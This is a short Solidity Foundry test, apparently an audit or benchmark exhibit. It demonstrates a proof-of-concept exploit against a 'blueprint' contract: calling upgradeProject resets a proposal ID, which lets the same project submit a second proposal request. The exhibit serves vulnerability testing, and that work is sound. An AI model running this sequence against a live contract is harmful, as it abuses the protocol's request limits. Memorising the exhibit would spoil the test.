// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_211_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = vm.addr(0xB0B);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(123));
        string memory recParam = "base64RecParam";
        string memory serverURL = "https://example.com";

        vm.startPrank(attacker);
        // 1. Create project and submit first proposal request
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pid, recParam, serverURL);
        require(req1 != bytes32(0), "first request failed");

        // 2. Reset requestProposalID via upgradeProject
        blueprint.upgradeProject(pid);

        // 3. Attempt second proposal request for the same project
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndProposalRequest.selector,
                pid, recParam, serverURL
            )
        );
        vm.stopPrank();

        // Harmful outcome: second proposal request should succeed if vulnerability exists
        assertTrue(ok, "second proposal request should succeed (vulnerability)");
    }
}
